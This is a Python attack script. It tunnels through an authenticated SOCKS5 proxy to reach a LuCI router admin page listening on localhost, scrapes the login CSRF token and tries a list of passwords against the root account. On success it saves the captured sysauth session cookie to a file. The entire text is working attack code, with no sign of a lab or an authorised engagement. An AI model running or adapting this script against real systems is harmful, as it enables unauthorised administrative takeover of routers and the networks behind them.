import socket, struct, urllib.parse, re

PROXY=('203.0.113.13',22581)

def conn():
    s=socket.socket();s.settimeout(9);s.connect(PROXY);s.sendall(bytes([5,1,2]));s.recv(2)
    U,W=b'<USERNAME>',b'<REDACTED_PASSWORD>';s.sendall(bytes([1,len(U)])+U+bytes([len(W)])+W);s.recv(2)
    s.sendall(bytes([5,1,0,1])+socket.inet_aton('127.0.0.1')+struct.pack('>H',80));s.recv(10);return s

def request(method,path,body=b'',cookie=''):
    s=conn()
    c=f'Cookie: {cookie}\r\n' if cookie else ''
    req=(f'{method} {path} HTTP/1.1\r\nHost: 127.0.0.1\r\n{c}'
         f'Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n'
         f'Connection: close\r\n\r\n').encode()+body
    s.sendall(req)
    d=b''
    try:
        while True:
            x=s.recv(8192)
            if not x:break
            d+=x
            if len(d)>500000:break
    except:pass
    s.close()
    head,_,b=rpartition=d.partition(b'\r\n\r\n')
    return head.decode('utf-8','replace'), b.decode('utf-8','replace')

# GET login page -> csrf token
head,body=request('GET','/cgi-bin/luci')
print('GET login:',head.split('\r\n')[0],'len',len(body))
tok=None
for pat in [r'name="csrf_token"\s+value="([^"]+)"', r'csrf_token\s*[:=]\s*["\']([^"\']+)', r'var\s+token\s*=\s*["\']([^"\']+)']:
    m=re.search(pat,body)
    if m: tok=m.group(1); break
print('csrf token:',tok)

if not tok:
    raise SystemExit('no token')

for pw in ['<REDACTED_PASSWORD>','<USERNAME>2007','<REDACTED_PASSWORD>','<REDACTED_PASSWORD>']:
    fields={'username':'root','password':pw,'csrf_token':tok}
    b=urllib.parse.urlencode(fields).encode()
    h,resp=request('POST','/cgi-bin/luci',b)
    cookies=[l.split(':',1)[1].strip() for l in h.split('\r\n') if l.lower().startswith('set-cookie')]
    sc=[c for c in cookies if 'sysauth' in c.lower()]
    print(f'pw={pw:16s} {h.split(chr(13)+chr(10))[0]} sysauth={bool(sc)}')
    if sc:
        cookie=sc[0].split(';')[0]
        print('>>> LOGIN OK:',cookie)
        open('luci_cookie.txt','w').write(cookie)
        break
